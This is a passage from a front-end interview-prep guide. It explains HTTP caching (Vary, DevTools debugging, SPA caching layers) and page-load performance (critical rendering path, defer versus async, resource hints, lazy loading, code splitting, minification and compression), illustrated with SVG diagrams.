<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 246" role="img" aria-label="Varying on Accept-Encoding gives two cached copies, varying on User-Agent gives one per browser string" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Vary: how many copies of one URL?</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Vary: Accept-Encoding</text>
  <rect x="14" y="52" width="70" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="49.0" y="72.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">gzip</text>
  <rect x="92" y="52" width="70" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="127.0" y="72.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">br</text>
  <text x="176" y="65" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">A few copies, each shared</text>
  <text x="176" y="81" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">by many users: many hits</text>
  <text x="14" y="118" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Vary: User-Agent</text>
  <rect x="14" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="36" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="58" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="80" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="102" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="124" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="146" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="168" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="190" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="212" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="234" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="256" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="278" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="300" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="322" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="344" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="366" y="128" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="14" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="36" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="58" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="80" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="102" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="124" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="146" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="168" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="190" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="212" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="234" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="256" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="278" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="300" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="322" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="344" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="366" y="148" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="14" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="36" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="58" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="80" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="102" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="124" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="146" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="168" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="190" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="212" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="234" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="256" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="278" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="300" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="322" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="344" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="366" y="168" width="17" height="15" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="200" y="204" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">and thousands more, one per browser string: few hits</text>
  <text x="200" y="221" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Vary: Cookie does the same, one copy per unique cookie.</text>
  <text x="200" y="238" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">For per-user responses use private instead.</text>
</svg>
```

The lesson for FE/edge config: keep `Vary` to low-cardinality headers (`Accept-Encoding`, sometimes `Accept` for content negotiation). Never `Vary` on high-cardinality headers if you want CDN caching to work. If responses genuinely differ per user, mark them `private` rather than trying to `Vary` a shared cache — it's the correct tool and it doesn't shred your hit rate.

### Q14. How do you test and debug caching behavior in DevTools?

Practical workflow in the **Network** panel:

- **Read the Size column.** "(memory cache)" / "(disk cache)" means a fresh cache hit (zero network). A `304` status means a revalidation hit (round trip, no body). A `200` with a real byte size means a full download.
- **Uncheck "Disable cache"** — it's off by default, but once ticked it applies whenever DevTools is open and *hides* your caching behavior. Turn it off to see real caching.
- **Test the *right* reload.** Normal reload uses the cache; **hard reload** (Ctrl/Cmd+Shift+R) bypasses it. To simulate a true repeat visit, navigate away and back, or open the URL fresh — don't hard-refresh.
- **Inspect response headers** on a request to confirm `Cache-Control`, `ETag`, `Age`, `Vary` are what you intended.
- **Application panel** → Cache Storage shows Service Worker caches; Service Workers shows the SW state and lets you update/unregister. **Back/forward cache** tester tells you if a page is bfcache-eligible and *why not* if it isn't.

The most common self-inflicted confusion is testing with "Disable cache" on or with hard refresh, then concluding caching "doesn't work." Test like a real returning user.

### Q15. Design a caching strategy for a typical SPA from scratch.

Layer the caches by asset type and volatility:

**1. Hashed static assets (JS, CSS, fonts, images) — cache forever.**
```http
Cache-Control: public, max-age=31536000, immutable
```
Content hashing (Q7) makes this safe: a change is a new filename, so there's never a stale-asset problem. This is the bulk of your bytes and the biggest repeat-visit win.

**2. The HTML shell — never trust it stale.**
```http
Cache-Control: no-cache
```
Store it but revalidate every time. It's small, and it's the pointer that hands out current asset hashes, so it must be current. Cheap 304s when unchanged.

**3. API data — per-response, at the app layer.** `private` + short `max-age` or `no-cache` with ETags for cacheable reads; `no-store` for secrets. A data library on top for key-based invalidation, dedup, and stale-while-revalidate.

**4. Optional Service Worker — for offline and instant repeat loads.** Precache the app shell (cache-first for hashed assets, network-first for API/HTML), with versioned caches cleaned on `activate` and a clear update path (`skipWaiting` + prompting the user to reload for a new version).

**5. Keep bfcache working** — no `unload` handlers, no `no-store` on the document — for instant back/forward.

The whole design reduces to one principle: **cache immutable things forever, revalidate the small pointer, and never cache secrets** — with content hashing as the trick that makes "forever" safe.

## Web Performance — Loading

### Summary

**What this topic covers**

Making the *first* load fast — everything between the user requesting a page and it becoming visible and usable. This is the loading half of web performance (the runtime/interaction half — reflow, jank, INP — is its own topic). The substance: optimizing the **critical rendering path** so the browser reaches first paint with the least blocking; **resource hints** (`preload`, `prefetch`, `preconnect`, `dns-prefetch`) to start the right requests early; **lazy loading** (`loading="lazy"`, dynamic `import()`, intersection-based) to defer what isn't needed yet; **code splitting** into route chunks so users download only what a page uses; **minification** and **tree-shaking** to cut dead bytes; **compression** (gzip/brotli); **image optimization** (modern formats, responsive `srcset`); and eliminating **render-blocking CSS/JS** with `defer`/`async` and critical CSS. The 16 questions here culminate in a "cut this page's load time" walkthrough. It builds directly on the network mechanics (HTTP & Networking) and caching (Browser Caching) and targets the loading Core Web Vitals — LCP and FCP.

**Mental model**

First-load performance is a race to **first paint** and then **interactive**, and the enemy is *work on the critical path*: bytes that must download, parse, and execute before the browser can show or respond. Picture the page load as a budget of time from request to LCP, and every render-blocking resource, every serialized request, every unused kilobyte spends that budget. The strategy has three moves that compose: **send less** (minify, tree-shake, compress, split, right-size images), **send it at the right time** (defer non-critical JS, lazy-load off-screen assets, hint critical ones early), and **unblock the render** (inline critical CSS, don't let scripts block parsing). A useful frame: the browser can't paint until it has the DOM *and* the CSSOM, and it can't stay responsive if the main thread is busy parsing a giant bundle — so the two levers are "get to a paintable state fast" and "don't ship more JS than the page needs." Optimize for the *critical path*, not for total bytes; a 2MB image below the fold matters far less than a 100KB render-blocking stylesheet.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 336" role="img" aria-label="Timelines of a plain, async and defer script: plain stops the parser for download and run, async only for the run, defer runs after parsing" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">When does a script stop the parser?</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="48" text-anchor="start">Plain</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="62" y="48" text-anchor="start">blocks for download and run</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="70" text-anchor="start">HTML</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="94" text-anchor="start">script</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="126" text-anchor="start">async</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="62" y="126" text-anchor="start">blocks only while it runs</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="148" text-anchor="start">HTML</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="172" text-anchor="start">script</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="204" text-anchor="start">defer</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="62" y="204" text-anchor="start">never blocks; runs in order</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="226" text-anchor="start">HTML</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="10" y="250" text-anchor="start">script</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="62" y="56" width="80" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="102" y="70" text-anchor="middle">parse</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="142" y="56" width="130" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="207" y="70" text-anchor="middle">stopped</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="272" y="56" width="110" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="327" y="70" text-anchor="middle">parse</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="142" y="80" width="90" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="187" y="94" text-anchor="middle">download</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="232" y="80" width="40" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="252" y="94" text-anchor="middle">run</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="62" y="134" width="170" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="147" y="148" text-anchor="middle">parse</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="232" y="134" width="40" height="20" rx="3"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="272" y="134" width="20" height="20" rx="3"/>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="142" y="158" width="90" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="187" y="172" text-anchor="middle">download</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="232" y="158" width="40" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="252" y="172" text-anchor="middle">run</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="62" y="212" width="190" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="157" y="226" text-anchor="middle">parse</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="142" y="236" width="90" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="187" y="250" text-anchor="middle">download</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="252" y="236" width="40" height="20" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="272" y="250" text-anchor="middle">run</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="62,270 382,270"/>
  <path fill="currentColor" fill-opacity=".8" d="M390,270L382,274.5L382,265.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="226" y="287" text-anchor="middle">time (not to scale)</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="310" text-anchor="middle">defer suits app code. async suits scripts that</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="325" text-anchor="middle">depend on nothing, such as analytics.</text>
</svg>
```

**Key terms**

- **Critical rendering path** — the sequence (HTML→DOM, CSS→CSSOM, render tree, layout, paint) the browser must complete for first paint.
- **Render-blocking** — a resource (CSS, sync JS) that prevents first paint until it's processed.
- **`defer` / `async`** — script attributes that stop JS from blocking HTML parsing.
- **Critical CSS** — the minimal above-the-fold CSS, inlined to avoid a blocking stylesheet round trip.
- **Resource hints** — `preload` (fetch now, high priority), `prefetch` (fetch for a future navigation, low priority), `preconnect`/`dns-prefetch` (warm a connection).
- **Lazy loading** — deferring a resource until it's needed (`loading="lazy"`, dynamic `import()`).
- **Code splitting** — breaking the bundle into chunks loaded on demand (per route/component).
- **Tree-shaking** — build-time elimination of unused (dead) exports.
- **Minification** — stripping whitespace/comments/renaming to shrink source.
- **LCP / FCP** — Largest / First Contentful Paint, the loading Core Web Vitals.
- **`srcset` / `sizes`** — responsive images so each device downloads an appropriately sized file.
- **Modern image formats** — WebP/AVIF, smaller than JPEG/PNG at equal quality.

**Why interviewers ask this**

"How do you make a slow page fast" is the single most common senior front-end question because it exercises the whole stack at once — network, rendering, bundling, images — and rewards *prioritization*. A junior answer is a laundry list ("minify, compress, use a CDN"); a senior answer starts with **measure** (Lighthouse/RUM, find the LCP element and what blocks it), identifies the *critical path*, and sequences fixes by impact. Interviewers listen for whether you know that render-blocking CSS and a giant sync bundle hurt far more than a below-the-fold image, whether you reach for the right tool (`preload` the LCP image, `defer` the analytics script, split the route), and whether you can name the metric each fix moves. It's the clearest test of whether you can reason about *where the time actually goes* rather than reciting optimizations.

**Common confusions**

- "`async` and `defer` are the same" — both unblock parsing, but `async` runs as soon as it downloads (order not guaranteed), `defer` runs after parsing in document order. Use `defer` for app scripts.
- "Minification and compression are the same" — minification rewrites source (build-time); compression (gzip/brotli) shrinks the transfer (server). They stack.
- "Preload everything" — preload competes for bandwidth; over-preloading *delays* the truly critical resource. Preload only the few things on the critical path.
- "Lazy-load everything" — lazy-loading the LCP/above-the-fold image *hurts* LCP. Lazy-load only below-the-fold.
- "Smaller bundle = faster" — total size matters less than *critical-path* size and parse/execute cost; splitting can beat shrinking.
- "CSS isn't render-blocking" — it is; the browser won't paint without the CSSOM.

**What follows from this topic**

This is the first-load counterpart to **Browser Caching** (which makes *repeat* loads fast) and rests on the network mechanics of **HTTP & Networking** (waterfalls, hints, protocol). The critical-rendering-path material connects to the browser's rendering internals; the runtime side (reflow, jank, INP, long tasks) is the **Web Performance — Runtime** topic. The bundling tools (tree-shaking, code splitting) tie into **Architecture & Tooling**, and the whole topic is measured by **Core Web Vitals** — LCP and FCP here, INP/CLS in the runtime and layout topics.

### Q1. Walk through the critical rendering path and where it blocks.

The **critical rendering path** is everything the browser must do between receiving HTML and painting pixels:

```
HTML ──parse──> DOM ─┐
                     ├─> Render Tree ─> Layout ─> Paint ─> Composite
CSS  ──parse──> CSSOM ┘
```

1. **HTML → DOM** — the parser builds the DOM tree incrementally as bytes arrive.
2. **CSS → CSSOM** — all CSS is parsed into the CSSOM. **CSS is render-blocking**: the browser won't build the render tree (and thus won't paint) until the CSSOM is complete, because it needs to know each node's computed styles.
3. **DOM + CSSOM → Render Tree** — only visible nodes with their styles.
4. **Layout (reflow)** — compute geometry (positions/sizes).
5. **Paint** — fill in pixels; **Composite** — assemble layers on the GPU.

Where it blocks:
- **Synchronous `<script>`** halts HTML parsing (the DOM stops growing) while it downloads and executes — and if it's below a stylesheet, it also waits for the CSSOM (scripts can read styles). This is why script placement and `defer`/`async` matter.
- **CSS** blocks *painting* — a big blocking stylesheet delays first paint even if the DOM is ready.

The optimization goal is to reach a complete-enough DOM+CSSOM fast: inline critical CSS (no blocking round trip), `defer` scripts (don't block parsing), and keep the critical CSS small.

### Q2. `defer` versus `async` versus a plain `<script>` — when do you use each?

```html
<script src="a.js"></script>              <!-- blocking -->
<script src="a.js" async></script>        <!-- async -->
<script src="a.js" defer></script>        <!-- deferred -->
```

```
Plain:  parse HTML ─[STOP: download+run]─ resume parse
async:  parse HTML ──────────────── (download in parallel)
                          ─[STOP: run on arrival]─ resume
defer:  parse HTML ──────────────── (download in parallel)
        finish parse ─[run in order]─ DOMContentLoaded
```

- **Plain `<script>`** — **parser-blocking**: HTML parsing stops until the script downloads *and* executes. Worst for load time; avoid in `<head>` for non-critical scripts.
- **`async`** — downloads in parallel with parsing, then **executes as soon as it arrives**, pausing the parser at that moment. Execution order is *not* guaranteed (whichever downloads first runs first). Good for **independent** scripts with no dependencies — analytics, ads.
- **`defer`** — downloads in parallel, but **executes only after HTML parsing completes**, in **document order**, just before `DOMContentLoaded`. Non-blocking *and* ordered. The right default for **application scripts** that depend on the DOM or on each other.

Rule: `defer` for your app code (ordered, non-blocking, DOM-ready), `async` for independent third-party scripts, plain only for a tiny inline script that must run synchronously. Module scripts (`<script type="module">`) are deferred by default.

### Q3. What are resource hints and when do you use each?

Resource hints let you tell the browser to start work early instead of waiting for natural discovery:

- **`preconnect`** — warm a cross-origin connection (DNS + TCP + TLS) you'll use imminently. For your API host, CDN, fonts origin. Reserve for 2–4 critical origins.
- **`dns-prefetch`** — just resolve DNS for an origin. Cheaper, lower-risk than preconnect; use for the long tail of third parties.
- **`preload`** — *fetch this resource now, high priority*, for something needed on the **current** page that the browser would otherwise discover late (a font referenced in CSS, the LCP hero image, a critical script/chunk). Must specify `as`.
  ```html
  <link rel="preload" as="font" href="/font.woff2" type="font/woff2" crossorigin>
  <link rel="preload" as="image" href="/hero.avif" fetchpriority="high">
  ```
- **`prefetch`** — *fetch this for a probable **future** navigation*, low priority, when the browser is idle. For the next route the user will likely visit (link on hover, next step in a flow). Sits in the cache ready.

The distinction that trips people up: **`preload` is for the current page (urgent, high priority); `prefetch` is for the next page (speculative, low priority).** Over-preloading backfires — every preload competes for bandwidth and can *delay* the genuinely critical resource, so hint sparingly and only for the critical path.

### Q4. Explain lazy loading and its main techniques.

**Lazy loading** defers loading a resource until it's actually needed, keeping the initial load lean.

**Images/iframes** — the native attribute:
```html
<img src="below-fold.jpg" loading="lazy" alt="...">
```
The browser skips it until it's near the viewport. **Never** put `loading="lazy"` on the LCP/above-the-fold image — that delays your largest paint. Above the fold, prefer `fetchpriority="high"`.

**JavaScript** — dynamic `import()` returns a promise and produces a separate chunk fetched on demand:
```javascript
button.addEventListener('click', async () => {
  const { openEditor } = await import('./editor.js'); // chunk loads on click
  openEditor();
});
```
Use for heavy features not needed at startup (a rich-text editor, a charting lib, a modal).

**Intersection-based** — `IntersectionObserver` (cross-ref Web APIs) fires when an element scrolls into view, so you load images, comments, or below-the-fold widgets exactly when they approach the viewport, without scroll-handler jank:
```javascript
const io = new IntersectionObserver((entries) => {
  for (const e of entries) if (e.isIntersecting) load(e.target);
});
```

The principle: load what the user can see and use *now*; defer everything else until it's needed or imminent. It shrinks the initial bundle and the number of initial requests, directly improving FCP/LCP.

### Q5. What is code splitting and how do you decide where to split?

**Code splitting** breaks one large bundle into smaller **chunks** loaded on demand, so a user downloads only the JS a given page actually uses instead of the entire app up front.

The bundler (webpack/Vite/Rollup) creates a split at each dynamic `import()`; frameworks wire route-level splits automatically.

Where to split, by impact:
- **Per route** — the highest-value split. The homepage shouldn't ship the admin dashboard's code. Each route becomes a chunk loaded on navigation.
- **Heavy on-demand features** — a WYSIWYG editor, a charts library, a video player, a date picker — split out and `import()` when the user opens that feature.
- **Above/below the fold** — defer components not visible on first render.
- **Vendor chunk** — split rarely-changing third-party code from your app code so it stays cached across deploys (ties into content-hash caching — cross-ref Browser Caching).

The tradeoff: too *few* splits ship dead code to every page; too *many* create a request waterfall of tiny chunks and lose caching efficiency. Aim for meaningful boundaries (routes, big features), and `modulepreload` the chunk a route is about to need so the split doesn't add a serialized round trip. Measure with a bundle analyzer to find the biggest unused-on-this-page dependencies and split those first.

### Q6. Minification, compression, and tree-shaking — how do they differ and stack?

Three distinct byte-reduction techniques that compose:

- **Minification** (build-time, source rewrite) — strips whitespace, comments, and shortens local variable names. `function calculateTotal(itemPrice)` → `function c(a)`. Reduces the *source* size. Tools: esbuild, Terser, SWC.
- **Tree-shaking** (build-time, dead-code elimination) — removes exported code that's never imported, relying on ESM's static `import`/`export` structure. Import one function from a utility library and tree-shaking drops the other 200. Requires ES modules and side-effect-free code (`"sideEffects": false`) to be effective.
- **Compression** (transfer-time) — the server applies gzip or brotli to the response; the browser decompresses. Shrinks the *bytes on the wire*, not the source. Brotli beats gzip on text.

They stack multiplicatively: tree-shaking removes unused *code*, minification shrinks what *remains*, compression shrinks the *transfer* of the minified result. A 1MB source might tree-shake to 600KB, minify to 400KB, and gzip to 120KB over the wire.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 254" role="img" aria-label="Bars shrinking from one megabyte of source to 600, 400 and 120 kilobytes" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Three cuts that stack</text>
  <text x="14" y="40" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Source</text>
  <rect x="14" y="46" width="300" height="20" fill="currentColor" fill-opacity="0.3"/>
  <text x="322" y="60" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">1 MB</text>
  <text x="14" y="86" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Tree-shake: drop unused exports</text>
  <rect x="14" y="92" width="180" height="20" fill="currentColor" fill-opacity="0.3"/>
  <text x="202" y="106" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">600 KB</text>
  <text x="14" y="132" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Minify: shorter names, no whitespace</text>
  <rect x="14" y="138" width="120" height="20" fill="currentColor" fill-opacity="0.3"/>
  <text x="142" y="152" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">400 KB</text>
  <text x="14" y="178" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Compress: gzip on the wire</text>
